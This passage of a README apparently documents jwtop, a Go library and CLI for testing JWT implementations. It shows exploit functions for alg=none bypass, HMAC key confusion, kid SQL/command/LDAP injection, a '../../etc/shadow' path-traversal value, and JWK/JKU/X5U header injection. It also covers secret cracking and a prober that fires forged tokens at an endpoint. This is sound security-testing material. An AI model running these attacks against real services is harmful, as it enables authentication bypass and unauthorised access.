| ECDSA | ES256, ES384, ES512 |
| None | none |

---

## Library Usage

Every CLI command is a thin wrapper around a composable Go package, published under this same module — install only what you need:

```sh
# Core operations (decode, verify, create, sign)
go get github.com/cerberauth/jwtop/jwt

# Token editor (re-sign and mutate existing tokens)
go get github.com/cerberauth/jwtop/jwt/editor

# Security exploit primitives
go get github.com/cerberauth/jwtop/jwt/exploit

# Server vulnerability prober
go get github.com/cerberauth/jwtop/jwt/crack
```

### Core operations — `jwt`

```go
import "github.com/cerberauth/jwtop/jwt"
```

**Decode** (no verification):

```go
decoded, err := jwt.Decode(tokenString)
// decoded.Header    → map[string]interface{}
// decoded.Claims    → map[string]interface{}
// decoded.Signature → base64url string
```

**Verify:**

```go
result, err := jwt.Verify(tokenString, jwt.VerifyOptions{
    Secret: []byte("mysecret"),
    // KeyPEM:  pemBytes,
    // JWKSURI: "https://example.com/.well-known/jwks.json",
})
// err is non-nil only for structural problems (malformed token, missing key).
// result.Valid is false when the signature doesn't match.
if result.Valid {
    fmt.Println("valid:", result.Claims)
} else {
    fmt.Println("invalid:", result.Error)
}
```

**Create:**

```go
// HMAC
token, err := jwt.CreateWithSecret(jwt.CreateOptions{
    Algorithm:  "HS256",
    Claims:     map[string]string{"sub": "user123", "role": "admin"},
    Expiration: time.Hour,
    IssuedAt:   true,
}, []byte("mysecret"))

// Asymmetric
token, err = jwt.Create(jwt.CreateOptions{
    Algorithm: "RS256",
    Claims:    map[string]string{"sub": "user123"},
}, privateKey)
```

**Generate keys:**

```go
// HMAC secret (crypto/rand; length defaults to the MAC output size, min enforced)
k, err := jwt.GenerateKeyPair(jwt.GenerateKeyOptions{Algorithm: "HS256"})
secret := k.Secret
b64url, _ := k.EncodeSecret(jwt.SecretFormatBase64URL)

// Asymmetric key pair (RSA >= 2048 enforced; PKCS#8 / PKIX PEM)
k, err = jwt.GenerateKeyPair(jwt.GenerateKeyOptions{Algorithm: "RS256", RSABits: 3072})
privPEM, pubPEM := k.PrivatePEM, k.PublicPEM
```

### Token editor — `jwt/editor`

Parse an existing token (without verifying it) and re-sign with a different algorithm or key.

```go
import "github.com/cerberauth/jwtop/jwt/editor"

te, err := editor.NewTokenEditor(existingToken)

signed, err := te.SignWithMethodAndKey(jwtlib.SigningMethodHS256, []byte("newsecret"))
signed, err  = te.SignWithKey(privateKey)
signed, err  = te.SignWithMethodAndRandomKey(jwtlib.SigningMethodRS256)
signed, err  = te.WithAlgNone()
noSig, err  := te.WithoutSignature()

// Adjust exp/nbf so the token is currently valid
valid := editor.NewTokenEditorWithValidClaims(te)
```

### Exploit primitives — `jwt/exploit`

```go
import "github.com/cerberauth/jwtop/jwt/exploit"

token, err  := exploit.AlgNone(tokenString)
tokens, err := exploit.AlgNoneAll(tokenString)      // all capitalisation variants
token, err   = exploit.BlankSecret(tokenString)
token, err   = exploit.NullSignature(tokenString)
token, err   = exploit.HMACConfusion(tokenString, pubPEM)
token, err   = exploit.KidSQLInjection(tokenString, exploit.DefaultKidSQLPayload, []byte("secret"))
tokens, err  = exploit.KidSQLInjectionAll(tokenString, []byte("secret"))           // one token per candidate table name
token, err   = exploit.KidPathTraversal(tokenString, exploit.DefaultKidPathTraversalPayload, []byte(""))
tokens, err  = exploit.KidPathTraversalAll(tokenString, []byte(""))                // one token per path traversal variant
token, err   = exploit.KidCommandInjection(tokenString, exploit.DefaultKidCommandInjectionPayload, []byte(""))
tokens, err  = exploit.KidCommandInjectionAll(tokenString, []byte(""))  // one token per shell payload variant
token, err   = exploit.KidLDAPInjection(tokenString, exploit.DefaultKidLDAPInjectionPayload, []byte(""))
tokens, err  = exploit.KidLDAPInjectionAll(tokenString, []byte(""))     // one token per LDAP payload variant
token, err   = exploit.KidInjection(tokenString, "../../etc/shadow", jwtlib.SigningMethodHS256, []byte(""))
token, err   = exploit.JWKInjection(tokenString, jwtlib.SigningMethodRS256)                    // generates key pair
token, err   = exploit.JWKInjectionWithKey(tokenString, jwtlib.SigningMethodRS256, privateKey) // use existing key
token, err   = exploit.JKUInjection(tokenString, jwtlib.SigningMethodRS256, jwksURL)                    // generates key pair
token, err   = exploit.JKUInjectionWithKey(tokenString, jwtlib.SigningMethodRS256, privateKey, jwksURL) // use existing key
token, srv, err := exploit.JKUInjectionWithLocalServer(tokenString, jwtlib.SigningMethodRS256, "127.0.0.1:0") // also hosts the JWKS
token, err   = exploit.X5CInjection(tokenString, jwtlib.SigningMethodRS256)                    // generates key pair + self-signed cert
token, err   = exploit.X5CInjectionWithKey(tokenString, jwtlib.SigningMethodRS256, privateKey) // use existing key
token, err   = exploit.X5UInjection(tokenString, jwtlib.SigningMethodRS256, certURL)                    // generates key pair + self-signed cert
token, err   = exploit.X5UInjectionWithKey(tokenString, jwtlib.SigningMethodRS256, privateKey, certURL) // use existing key
token, srv, err := exploit.X5UInjectionWithLocalServer(tokenString, jwtlib.SigningMethodRS256, "127.0.0.1:0") // also hosts the certificate

// HMAC secret cracking
result, err := exploit.CrackSecret(tokenString, exploit.WeakSecrets(), 8)
if result.Found {
    fmt.Println("secret:", result.Secret)
}
secrets, err := exploit.SecretsFromFile("/path/to/wordlist.txt")
```

### Server prober — `jwt/crack`

```go
import "github.com/cerberauth/jwtop/jwt/crack"

results, err := crack.ProbeAll(ctx, tokenString, crack.ProbeOptions{
    URL:            "https://api.example.com/protected",
    ExpectedStatus: 200,
    PublicKeyPEM:   pubPEM, // nil skips hmacconfusion
    Candidates:     exploit.DefaultSecrets,
    Workers:        8,
    // TokenLocation defaults to Authorization: Bearer <token> when omitted.
    TokenLocation: crack.TokenLocation{In: "cookie", Name: "session"},
    // Fuzz enables claim-mutation fuzzing (off by default); FuzzMaxStringLen
    // defaults to fuzz.DefaultMaxStringLen when left at 0.
    Fuzz: true,
})
for _, r := range results {
    switch {
    case r.Skipped:
        fmt.Printf("[-] %s  skipped (%s)\n", r.Name, r.SkipReason)
    case r.Err != nil:
        fmt.Printf("[!] %s  error: %v\n", r.Name, r.Err)
    case r.Status == 200:
        fmt.Printf("[+] %s  VULNERABLE\n", r.Name)
    default:
        fmt.Printf("[ ] %s  %d\n", r.Name, r.Status)
    }
}
```

#### Embedding the checks

`crack.Checks()` is jwtop's [harnessx check pack](https://www.cerberauth.com/docs/harnessx/guides/check-packs/): `jwt.*` IDs, an internal `jwt.baseline`, findings reported as observations. Register it in another harnessx engine with `harnessx/embed`, building the pack context with `crack.NewProbeCtx`:

```go
checks, err := embed.Checks(crack.Checks(), embed.Options{
    Scope:     harnessx.ScopePerResource,
    DependsOn: []harnessx.CheckID{"api.discover"},
    Context: func(ctx context.Context, _ harnessx.Target, res *harnessx.Resource) (any, error) {
        return crack.NewProbeCtx(tokenFor(res), crack.ProbeOptions{URL: res.URL})
    },
})
```

### Key utilities

```go
pubKey, err  := jwt.LoadPublicKeyFromPEM(pemBytes)
privKey, err := jwt.LoadPrivateKeyFromPEM(pemBytes)
key, err     := jwt.GenerateKey(jwt.SigningMethodRS256)
keyfunc, err := jwt.FetchJWKS("https://example.com/.well-known/jwks.json")
keyfunc, err = jwt.FetchJWKSWithClient(ctx, jwksURL, httpClient)
method, err  := jwt.ParseSigningMethod("ES256")
ok           := jwt.IsJWT(tokenString)
```

---

## Acknowledgements

- **[jwt_tool](https://github.com/ticarpi/jwt_tool)** by [@ticarpi](https://github.com/ticarpi) — the reference JWT attack toolkit. The `exploit` package reproduces the key attacks covered by jwt_tool: alg=none bypass, HMAC confusion, null signature, blank secret, and kid header injection.
- **[vulnapi](https://github.com/cerberauth/vulnapi)** — the CerberAuth API vulnerability scanner, which provided the implementation patterns for the exploit and crack packages.

---

## License

MIT © [CerberAuth](https://www.cerberauth.com/) — see [LICENSE](https://github.com/cerberauth/jwtop/blob/main/LICENSE) for details.
